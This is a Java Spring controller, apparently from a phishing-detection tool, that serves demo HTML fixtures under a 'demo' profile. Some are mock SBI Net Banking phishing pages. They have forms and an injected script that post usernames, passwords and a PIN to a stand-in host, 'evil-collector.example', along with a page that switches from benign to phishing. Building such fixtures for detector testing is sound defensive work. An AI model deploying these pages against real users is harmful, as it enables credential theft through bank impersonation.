package com.phishguard.controller;

import java.util.Map;
import java.util.concurrent.atomic.AtomicInteger;
import org.springframework.context.annotation.Profile;
import org.springframework.http.MediaType;
import org.springframework.web.bind.annotation.*;

/**
 * Local phishing & benign demo fixtures, active ONLY when the "demo" Spring profile is enabled.
 */
@Profile("demo")
@RestController
@RequestMapping("/demo")
public class DemoFixtureController {

    private final AtomicInteger mutatingSiteVersion = new AtomicInteger(1);

    @GetMapping(value = "/phish-sbi", produces = MediaType.TEXT_HTML_VALUE)
    public String phishSbi() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>SBI Net Banking - Account Verification</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;background:#f8fafc;">
              <h1>SBI Net Banking</h1>
              <p>Urgent: verify your account immediately to avoid suspension.</p>
              <form action="http://evil-collector.example/collect" method="post">
                <input type="text" name="username" placeholder="Username" />
                <input type="password" name="password" placeholder="Password" />
                <button type="submit">Login</button>
              </form>
              <script>
                setTimeout(function() {
                  var f = document.createElement('form');
                  f.action = 'http://evil-collector.example/pin';
                  f.method = 'post';
                  var p = document.createElement('input');
                  p.type = 'password';
                  p.name = 'pin';
                  f.appendChild(p);
                  document.body.appendChild(f);
                }, 2000);
                document.addEventListener('click', function() {
                  window.open('/demo/target', '_blank');
                }, { once: true });
              </script>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/safe-bank", produces = MediaType.TEXT_HTML_VALUE)
    public String safeBank() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Example Safe Portal</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Example Safe Portal</h1>
              <p>Welcome to our informational portal. No external credential harvesting or popups.</p>
              <a href="/demo/target">Learn More</a>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/target", produces = MediaType.TEXT_HTML_VALUE)
    public String target() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Demo Target Landing</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Demo Target Landing Page</h1>
              <p>This page is the landing destination for demo fixture navigation/popups.</p>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/news-sbi", produces = MediaType.TEXT_HTML_VALUE)
    public String newsSbi() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Financial Daily - SBI Quarterly Results</title></head>
            <body style="margin:0;padding:24px;font-family:sans-serif;">
              <h1>Financial Daily News</h1>
              <p>State Bank of India (SBI) reported steady quarterly deposit growth in its latest financial filing.</p>
              <p>Analysts noted stable net interest margins across public-sector banks.</p>
            </body>
            </html>
            """;
    }

    @PostMapping("/mutating-site/state")
    public Map<String, Object> setMutatingSiteVersion(@RequestParam(defaultValue = "2") int version) {
        int clamped = (version <= 1) ? 1 : 2;
        mutatingSiteVersion.set(clamped);
        return Map.of("mutatingSiteVersion", clamped);
    }

    @GetMapping("/mutating-site/state")
    public Map<String, Object> getMutatingSiteVersion() {
        return Map.of("mutatingSiteVersion", mutatingSiteVersion.get());
    }

    @GetMapping(value = "/mutating-site", produces = MediaType.TEXT_HTML_VALUE)
    public String mutatingSite() {
        if (mutatingSiteVersion.get() <= 1) {
            return """
                <!DOCTYPE html>
                <html lang="en">
                <head><meta charset="UTF-8"><title>Horizon Portal - Community Updates</title></head>
                <body style="margin:0;padding:28px;font-family:sans-serif;background:#f8fafc;color:#0f172a;">
                  <h1>Horizon Community Portal</h1>
                  <p>Welcome to our public information page. Read our latest community announcements and schedules.</p>
                  <p>No login or sensitive information is required to browse public articles.</p>
                </body>
                </html>
                """;
        }
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Horizon Portal - Urgent Account Verification</title></head>
            <body style="margin:0;padding:28px;font-family:sans-serif;background:#fff1f2;color:#0f172a;">
              <div style="background:#dc2626;color:#fff;padding:12px;border-radius:6px;margin-bottom:16px;">
                <strong>SBI Net Banking — Urgent Security Verification Required</strong>
              </div>
              <h1>Horizon Community Portal</h1>
              <p>Your account requires immediate verification. Enter your credentials below to restore access.</p>
              <form action="http://evil-collector.example/collect" method="post" style="margin-top:16px;">
                <input type="text" name="username" placeholder="Username" />
                <input type="password" name="password" placeholder="Password" />
                <button type="submit">Verify Now</button>
              </form>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/site-a", produces = MediaType.TEXT_HTML_VALUE)
    public String siteA() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Horizon Mirror Portal</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;">
              <h1>Horizon Mirror Portal</h1>
              <p>Welcome to Horizon regional documentation and public knowledge base.</p>
              <p>Browse our guides, release notes, and developer references.</p>
              <script>
                document.addEventListener('click', function() {
                  window.location.assign('http://127.0.0.1:8080/demo/site-a-mirror');
                }, { once: true });
              </script>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/site-a-mirror", produces = MediaType.TEXT_HTML_VALUE)
    public String siteAMirror() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Horizon Mirror Portal</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;">
              <h1>Horizon Mirror Portal</h1>
              <p>Welcome to Horizon regional documentation and public knowledge base.</p>
              <p>Browse our guides, release notes, and developer references.</p>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/site-a-phish-mirror", produces = MediaType.TEXT_HTML_VALUE)
    public String siteAPhishMirror() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Horizon Mirror Portal</title></head>
            <body style="margin:0;padding:24px;height:100vh;font-family:sans-serif;">
              <h1>Horizon Mirror Portal</h1>
              <p>Welcome to Horizon regional documentation and public knowledge base.</p>
              <form action="http://evil-collector.example/collect" method="post">
                <input type="password" name="pwd" placeholder="Password" />
                <button type="submit">Continue</button>
              </form>
            </body>
            </html>
            """;
    }

    @GetMapping(value = "/unrelated-page", produces = MediaType.TEXT_HTML_VALUE)
    public String unrelatedPage() {
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head><meta charset="UTF-8"><title>Completely Different Ad Network</title></head>
            <body style="margin:0;padding:24px;font-family:monospace;">
              <h2>Win a Free Prize Today</h2>
              <div>Limited promotional offer for visitors.</div>
            </body>
            </html>
            """;
    }
}
